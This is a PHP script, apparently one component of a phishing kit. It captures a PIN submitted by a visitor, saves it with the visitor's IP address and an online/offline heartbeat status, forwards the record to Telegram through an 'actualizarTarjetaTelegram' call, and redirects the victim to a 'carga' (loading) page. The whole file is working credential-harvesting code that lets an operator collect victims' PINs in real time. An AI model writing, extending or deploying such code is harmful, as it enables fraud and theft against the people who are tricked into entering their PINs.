<?php
@session_start();
require_once __DIR__ . '/config.php';

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') !== 'POST' && empty($jsonData)) {
    $sidGet = limpiarId((string)($_GET['sid'] ?? ''));
    header('Location: ' . ($sidGet !== '' ? ('pin.php?sid=' . urlencode($sidGet)) : 'pin.php'));
    exit;
}

$sid = limpiarId((string)(
    $_POST['sid']
    ?? $jsonData['sid']
    ?? $_GET['sid']
    ?? ($_SESSION['user_sid'] ?? '')
));
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$pin = trim((string)(
    $_POST['num_pin']
    ?? $jsonData['num_pin']
    ?? $_POST['pin']
    ?? $jsonData['pin']
    ?? ''
));

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

$s =& $sesiones[$sid];
if ($pin !== '') {
    $s['pin'] = $pin;
}
$s['desconectado_pendiente_desde'] = null;
$s['ultimo_latido'] = time();
$enLinea = estaEnLinea($s);
$s['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
$s['estado'] = '🔢 PIN enviado';
$s['destino'] = 'carga';
$s['error'] = false;
if (!isset($s['ip'])) {
    $s['ip'] = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
}

actualizarTarjetaTelegram($sid, $s, false);
guardarSesiones($sesiones);

$redirect = 'carga.php?sid=' . urlencode($sid);
if ($esAjax) {
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
    exit;
}

header('Location: ' . $redirect);
exit;
